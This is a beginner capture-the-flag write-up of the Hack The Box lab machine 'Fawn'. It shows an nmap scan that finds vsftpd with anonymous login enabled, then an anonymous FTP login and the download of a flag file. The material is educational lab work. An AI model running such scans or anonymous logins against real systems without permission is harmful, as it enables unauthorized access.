# HTB Labs: Fawn

First, let us scan the machine using nmap. For this, I've used several flags to get as much information I could.

```bash
[us-starting-point-1-dhcp]─[10.10.15.50]─[sammariumm@htb-olfo8jh0j8]─[~]
└──╼ [★]$ nmap -sS -sV -sC -O 10.129.107.123
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-04-12 07:20 CDT
Nmap scan report for 10.129.107.123
Host is up (0.23s latency).
Not shown: 999 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
| ftp-syst:
|   STAT:
| FTP server status:
|      Connected to ::ffff:10.10.15.50
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 4
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rw-r--r--    1 0        0              32 Jun 04  2021 flag.txt
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.94SVN%E=4%D=4/12%OT=21%CT=1%CU=42939%PV=Y%DS=2%DC=I%G=Y%TM=69DB
OS:8E79%P=x86_64-pc-linux-gnu)SEQ(SP=102%GCD=1%ISR=110%TI=Z%CI=Z%II=I%TS=A)
OS:OPS(O1=M552ST11NW7%O2=M552ST11NW7%O3=M552NNT11NW7%O4=M552ST11NW7%O5=M552
OS:ST11NW7%O6=M552ST11)WIN(W1=FE88%W2=FE88%W3=FE88%W4=FE88%W5=FE88%W6=FE88)
OS:ECN(R=Y%DF=Y%T=40%W=FAF0%O=M552NNSNW7%CC=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%
OS:F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T
OS:5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=
OS:Z%F=R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(R=Y%DF
OS:=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=40
OS:%CD=S)

Network Distance: 2 hops
Service Info: OS: Unix

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 120.14 seconds
```

From this, we can see that port 21 is open, which indicates that it uses FTP. Additionally, in this scan, we can see that anonymous login is allowed. Let's try logging in using '`anonymous`' as the user.

```bash
[us-starting-point-1-dhcp]─[10.10.15.50]─[sammariumm@htb-olfo8jh0j8]─[~]
└──╼ [★]$ ftp 10.129.107.123
Connected to 10.129.107.123.
220 (vsFTPd 3.0.3)
Name (10.129.107.123:root): anonymous
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls -l
229 Entering Extended Passive Mode (|||34989|)
150 Here comes the directory listing.
-rw-r--r--    1 0        0              32 Jun 04  2021 flag.txt
226 Directory send OK.
ftp> cat flag.txt
?Invalid command.
ftp> get flag.txt
local: flag.txt remote: flag.txt
229 Entering Extended Passive Mode (|||32429|)
150 Opening BINARY mode data connection for flag.txt (32 bytes).
100% |**********************************************|    32       58.52 KiB/s    00:00 ETA
226 Transfer complete.
32 bytes received in 00:00 (0.13 KiB/s)
ftp> exit
221 Goodbye.
```

Luckily, logging in as `anonymous` did not require any password. This allowed us to download the flag on our machine using the `get` command.

```bash
┌─[us-starting-point-1-dhcp]─[10.10.15.50]─[sammariumm@htb-olfo8jh0j8]─[~]
└──╼ [★]$ ls -l
total 41
...
-rw-r--r-- 1 sammariumm sammariumm   32 Jun  3  2021 flag.txt
...
┌─[us-starting-point-1-dhcp]─[10.10.15.50]─[sammariumm@htb-olfo8jh0j8]─[~]
└──╼ [★]$ cat flag.txt
<flag>
```
